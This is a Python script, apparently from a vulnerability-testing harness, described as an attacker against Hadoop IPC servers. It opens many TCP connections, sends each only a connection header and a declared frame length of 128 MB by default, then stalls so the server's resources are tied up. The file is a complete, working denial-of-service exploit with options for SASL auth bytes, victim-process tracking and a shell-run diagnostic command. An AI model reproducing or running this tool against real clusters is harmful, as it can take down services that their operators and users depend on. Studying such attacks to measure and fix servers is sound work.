#!/usr/bin/env python3
"""C1 attacker: open N TCP connections to a Hadoop IPC port; on each send only the
connection header and a declared frame length (11 bytes), then stall.

Per connection: b"hrpc" + [version 9, service class 0, auth protocol] + int32 length.
Kerberos arm (2026-12-08) change from the stage-2 copy: --auth selects the auth-protocol byte
(0 = NONE as in stage 2; -33 = SASL, sent as 0xDF); server replies are logged up to 512 bytes (hex).
The attacker holds no Kerberos credential: standard library raw sockets only.
Logs one JSON line per event to --log. Standard library only; run with python3 -I.
"""
import argparse, json, os, socket, struct, subprocess, sys, time

ap = argparse.ArgumentParser()
ap.add_argument("--host", required=True)
ap.add_argument("--port", type=int, default=8020)
ap.add_argument("--n", type=int, required=True)
ap.add_argument("--len", dest="length", type=int, default=134217728)
ap.add_argument("--gap", type=float, default=0.25)
ap.add_argument("--hold", type=float, default=300.0)
ap.add_argument("--pid", type=int, default=0, help="victim pid: stop early when it exits")
ap.add_argument("--histo-at", type=int, default=0, help="after connection K run --histo-cmd once")
ap.add_argument("--histo-cmd", default="")
ap.add_argument("--auth", type=int, default=0, help="auth protocol byte: 0 NONE, -33 SASL")
ap.add_argument("--log", required=True)
a = ap.parse_args()

logf = open(a.log, "a", buffering=1)
def log(**kw):
    kw["t"] = round(time.time(), 3)
    logf.write(json.dumps(kw) + "\n")

def alive():
    return a.pid == 0 or os.path.exists("/proc/%d" % a.pid)

socks = {}       # i -> socket
closed = {}      # i -> (time, how)
def check():
    for i, s in list(socks.items()):
        if i in closed:
            continue
        try:
            d = s.recv(4096, socket.MSG_DONTWAIT)
            if d == b"":
                closed[i] = (time.time(), "eof"); log(ev="server_close", i=i, how="eof")
            else:
                log(ev="server_data", i=i, nbytes=len(d), head=d[:512].hex())
        except BlockingIOError:
            pass
        except OSError as e:
            closed[i] = (time.time(), type(e).__name__); log(ev="server_close", i=i, how=type(e).__name__)

payload = b"hrpc" + bytes([9, 0, a.auth & 0xFF]) + struct.pack(">i", a.length)
log(ev="start", host=a.host, port=a.port, n=a.n, length=a.length, gap=a.gap, hold=a.hold, pid=a.pid,
    auth=a.auth, payload=payload.hex())
sent = 0
stop_reason = "cap"
for i in range(1, a.n + 1):
    if not alive():
        stop_reason = "victim_exited"; break
    try:
        s = socket.create_connection((a.host, a.port), timeout=5)
        s.settimeout(None)  # blocking socket: recv(MSG_DONTWAIT) then raises BlockingIOError, not a 5 s timeout
        s.sendall(payload)
    except OSError as e:
        log(ev="connect_fail", i=i, err=type(e).__name__ + ": " + str(e))
        stop_reason = "connect_fail"; break
    socks[i] = s; sent = i
    log(ev="sent", i=i, lport=s.getsockname()[1])
    if a.histo_at and i == a.histo_at and a.histo_cmd:
        time.sleep(3); check()
        log(ev="histo_begin", i=i)
        subprocess.run(a.histo_cmd, shell=True)
        log(ev="histo_end", i=i)
    time.sleep(a.gap)
    check()
log(ev="sent_done", sent=sent, stop_reason=stop_reason)

t_end = time.time() + a.hold
t_dead = None
while time.time() < t_end:
    time.sleep(1); check()
    if not alive():
        if t_dead is None:
            t_dead = time.time(); log(ev="victim_exited_seen")
        elif time.time() - t_dead > 5:
            stop_reason = stop_reason if stop_reason != "cap" else "victim_exited_in_hold"; break
check()
log(ev="end", sent=sent, closed_by_server=len(closed),
    first_close=min(closed) if closed else None, stop_reason=stop_reason)
for s in socks.values():
    try: s.close()
    except OSError: pass
print(json.dumps({"sent": sent, "closed_by_server": len(closed), "stop_reason": stop_reason}))
